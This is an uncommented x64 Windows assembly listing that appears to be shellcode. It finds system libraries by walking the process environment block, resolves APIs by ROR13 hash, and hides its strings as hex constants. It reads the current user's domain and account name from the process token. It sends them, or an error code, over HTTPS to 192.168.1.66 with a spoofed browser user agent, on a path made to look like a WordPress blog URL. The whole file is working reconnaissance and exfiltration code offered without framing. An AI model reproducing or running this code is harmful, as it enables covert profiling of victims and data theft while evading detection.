start:
    cld
    push rbp
    push rbx
    push rsi
    push rdi
    push r12
    push r13
    push r14
    push r15
    mov rbp, rsp
    sub rsp, 4096
    and rsp, 0xFFFFFFFFFFFFFFF0

peb_walk:
    mov rcx, 0x60
    mov r8, qword ptr gs:[rcx]
    mov rdi, [r8 + 0x18]
    mov rdi, [rdi + 0x30]

find_k32:
    mov rbx, [rdi + 0x10]
    mov rsi, [rdi + 0x40]
    mov rdi, [rdi]
    cmp byte ptr [rsi + 24], 0
    jne find_k32
    mov dl, 0x4b
    cmp byte ptr [rsi], dl
    jne find_k32
    mov r12, rbx

get_k32_apis:
    mov rcx, r12
    mov r8d, 0xec0e4e8e
    call lookup_api
    mov [rbp - 8], rax

    mov rcx, r12
    mov r8d, 0x0ffd97fb
    call lookup_api
    mov [rbp - 16], rax

    mov rcx, r12
    mov r8d, 0xefe297c0
    call lookup_api
    mov [rbp - 136], rax

    mov rcx, r12
    mov r8d, 0xe60dfa02
    call lookup_api
    mov [rbp - 144], rax

load_wininet:
    mov rax, 0x2e74656e696e6977
    mov [rbp - 512], rax
    mov eax, 0x006c6c64
    mov [rbp - 504], eax
    lea rcx, [rbp - 512]
    sub rsp, 32
    call [rbp - 8]
    add rsp, 32
    mov r13, rax

get_wininet_apis:
    mov rcx, r13
    mov r8d, 0x57e84429
    call lookup_api
    mov [rbp - 24], rax

    mov rcx, r13
    mov r8d, 0x1e4be80e
    call lookup_api
    mov [rbp - 32], rax

    mov rcx, r13
    mov r8d, 0xf7de769f
    call lookup_api
    mov [rbp - 40], rax

    mov rcx, r13
    mov r8d, 0x2de6be9d
    call lookup_api
    mov [rbp - 48], rax

    mov rcx, r13
    mov r8d, 0xfa9b69c7
    call lookup_api
    mov [rbp - 56], rax

    mov rcx, r13
    mov r8d, 0xf5efa00d
    call lookup_api
    mov [rbp - 64], rax

load_advapi32:
    mov rax, 0x3233697061766461
    mov [rbp - 512], rax
    mov dword ptr [rbp - 504], 0x6c6c642e
    mov byte ptr [rbp - 500], 0
    lea rcx, [rbp - 512]
    sub rsp, 32
    call [rbp - 8]
    add rsp, 32
    mov r11, rax

get_advapi32_apis:
    mov rcx, r11
    mov r8d, 0x591ea70f
    call lookup_api
    mov [rbp - 72], rax

    mov rcx, r11
    mov r8d, 0xdbdb6e5a
    call lookup_api
    mov [rbp - 80], rax

    mov rcx, r11
    mov r8d, 0x64ac4407
    call lookup_api
    mov [rbp - 120], rax

inet_open:
    mov rax, 0x2f616c6c697a6f4d
    mov [rbp - 512], rax
    mov rax, 0x6e69572820302e35
    mov [rbp - 504], rax
    mov rax, 0x20544e2073776f64
    mov [rbp - 496], rax
    mov rax, 0x6957203b302e3031
    mov [rbp - 488], rax
    mov rax, 0x343678203b34366e
    mov [rbp - 480], rax
    mov rax, 0x57656c7070412029
    mov [rbp - 472], rax
    mov rax, 0x33352f74694b6265
    mov [rbp - 464], rax
    mov rax, 0x484b282036332e37
    mov [rbp - 456], rax
    mov rax, 0x6b696c202c4c4d54
    mov [rbp - 448], rax
    mov rax, 0x296f6b6365472065
    mov [rbp - 440], rax
    mov rax, 0x2f656d6f72684320
    mov [rbp - 432], rax
    mov rax, 0x2e302e302e363431
    mov [rbp - 424], rax
    mov rax, 0x6972616661532030
    mov [rbp - 416], rax
    mov rax, 0x0036332e3733352f
    mov [rbp - 408], rax
    lea rcx, [rbp - 512]
    xor r9, r9
    xor r8, r8
    xor rdx, rdx
    sub rsp, 48
    mov qword ptr [rsp + 32], r9
    call [rbp - 24]
    add rsp, 48
    test rax, rax
    jz ti_done
    mov r14, rax

inet_connect:
    mov rax, 0x2e3836312e323931
    mov [rbp - 512], rax
    mov eax, 0x36362e31
    mov [rbp - 504], eax
    mov byte ptr [rbp - 500], 0
    lea rdx, [rbp - 512]
    mov rcx, r14
    mov r8, 443
    xor r9, r9
    sub rsp, 64
    mov qword ptr [rsp + 32], r9
    mov rax, 3
    mov qword ptr [rsp + 40], rax
    xor rax, rax
    mov qword ptr [rsp + 48], rax
    mov qword ptr [rsp + 56], rax
    call [rbp - 32]
    add rsp, 64
    test rax, rax
    jz close_inet_session
    mov r15, rax

execute_payload:
    sub rsp, 32
    call [rbp - 144]
    add rsp, 32
    mov r13d, eax

    mov ecx, 0x400
    xor edx, edx
    mov r8d, r13d
    sub rsp, 32
    call [rbp - 136]
    add rsp, 32
    test rax, rax
    jz fail_open

    mov [rbp - 128], rax

    mov rcx, [rbp - 128]
    mov edx, 8
    lea r8, [rbp - 88]
    sub rsp, 32
    call [rbp - 72]
    add rsp, 32
    test eax, eax
    jnz opt_ok

    mov rcx, [rbp - 128]
    sub rsp, 32
    call [rbp - 16]
    add rsp, 32
    jmp fail_open

opt_ok:
    mov rcx, [rbp - 128]
    sub rsp, 32
    call [rbp - 16]
    add rsp, 32

    mov rcx, [rbp - 88]
    mov edx, 1
    lea r8, [rbp - 1024]
    mov r9d, 512
    sub rsp, 48
    lea rax, [rbp - 96]
    mov qword ptr [rsp + 32], rax
    call [rbp - 80]
    add rsp, 48
    test eax, eax
    jz fail_gti

    lea rax, [rbp - 1024]
    mov rsi, [rax]

    mov dword ptr [rbp - 1920], 256
    mov dword ptr [rbp - 1924], 256

    xor ecx, ecx
    mov rdx, rsi
    lea r8, [rbp - 1656]
    lea r9, [rbp - 1920]
    lea rax, [rbp - 1400]
    sub rsp, 64
    mov qword ptr [rsp + 32], rax
    lea rax, [rbp - 1924]
    mov qword ptr [rsp + 40], rax
    lea rax, [rbp - 1932]
    mov qword ptr [rsp + 48], rax
    call [rbp - 120]
    add rsp, 64
    test eax, eax
    jz fail_lookup

    lea rsi, [rbp - 1400]
    lea rdi, [rbp - 1024]
.dom_copy:
    lodsb
    test al, al
    jz .dom_done
    stosb
    jmp .dom_copy
.dom_done:
    mov al, 0x5c
    stosb
    lea rsi, [rbp - 1656]
.name_copy:
    lodsb
    test al, al
    jz .name_done
    stosb
    jmp .name_copy
.name_done:
    mov byte ptr [rdi], 0
    lea rax, [rbp - 1024]
    sub rdi, rax
    mov [rbp - 104], rdi

    mov rcx, [rbp - 88]
    sub rsp, 32
    call [rbp - 16]
    add rsp, 32
    jmp post_result

fail_open:
    mov dword ptr [rbp - 1024], 0x004e504f
    mov qword ptr [rbp - 104], 3
    jmp post_result

fail_gti:
    mov rcx, [rbp - 88]
    sub rsp, 32
    call [rbp - 16]
    add rsp, 32
    mov dword ptr [rbp - 1024], 0x00495447
    mov qword ptr [rbp - 104], 3
    jmp post_result

fail_lookup:
    mov rcx, [rbp - 88]
    sub rsp, 32
    call [rbp - 16]
    add rsp, 32
    mov dword ptr [rbp - 1024], 0x00504b4c
    mov qword ptr [rbp - 104], 3
    jmp post_result

post_result:
    mov eax, 0x54534f50
    mov dword ptr [rbp - 512], eax
    mov byte ptr [rbp - 508], 0
    lea rdx, [rbp - 512]

    mov rax, 0x772f65726168732f
    mov [rbp - 544], rax
    mov rax, 0x6e65746e6f632d70
    mov [rbp - 536], rax
    mov rax, 0x0000676f6c622f74
    mov [rbp - 528], rax
    lea r8, [rbp - 544]

    mov rcx, r15
    xor r9, r9
    sub rsp, 64
    mov qword ptr [rsp + 32], r9
    mov qword ptr [rsp + 40], r9
    mov eax, 0x84803000
    mov qword ptr [rsp + 48], rax
    mov qword ptr [rsp + 56], r9
    call [rbp - 40]
    add rsp, 64
    test rax, rax
    jz close_inet_session
    mov [rbp - 112], rax

ssl_option:
    mov dword ptr [rbp - 120], 0x3380
    mov rcx, [rbp - 112]
    mov edx, 31
    lea r8, [rbp - 120]
    mov r9, 4
    sub rsp, 32
    call [rbp - 64]
    add rsp, 32

http_post:
    mov rcx, [rbp - 112]
    xor rdx, rdx
    xor r8, r8
    mov rax, [rbp - 104]
    lea r9, [rbp - 1024]
    sub rsp, 48
    mov qword ptr [rsp + 32], rax
    call [rbp - 48]
    add rsp, 48

close_http_request:
    mov rcx, [rbp - 112]
    sub rsp, 32
    call [rbp - 56]
    add rsp, 32

close_inet_connect:
    mov rcx, r15
    sub rsp, 32
    call [rbp - 56]
    add rsp, 32

close_inet_session:
    mov rcx, r14
    sub rsp, 32
    call [rbp - 56]
    add rsp, 32

ti_done:
    mov rsp, rbp
    pop r15
    pop r14
    pop r13
    pop r12
    pop rdi
    pop rsi
    pop rbx
    pop rbp
    ret

lookup_api:
    push rbx
    push rdi
    push rsi
    push r12

    mov rbx, rcx
    mov eax, [rbx + 0x3C]
    mov edi, [rbx + rax + 0x88]
    add rdi, rbx

    mov ecx, [rdi + 0x18]
    mov eax, [rdi + 0x20]
    add rax, rbx
    mov r12, rax

ti_name_scan:
    jecxz ti_api_miss
    dec ecx
    mov esi, [r12 + rcx * 4]
    add rsi, rbx
    xor eax, eax
    xor edx, edx

ti_ror13_loop:
    lodsb
    test al, al
    jz ti_hash_cmp
    ror edx, 13
    add edx, eax
    jmp ti_ror13_loop

ti_hash_cmp:
    cmp edx, r8d
    jne ti_name_scan

    mov eax, [rdi + 0x24]
    add rax, rbx
    movzx ecx, word ptr [rax + rcx * 2]

    mov eax, [rdi + 0x1C]
    add rax, rbx
    mov eax, [rax + rcx * 4]
    add rax, rbx

    pop r12
    pop rsi
    pop rdi
    pop rbx
    ret

ti_api_miss:
    xor rax, rax
    pop r12
    pop rsi
    pop rdi
    pop rbx
    ret
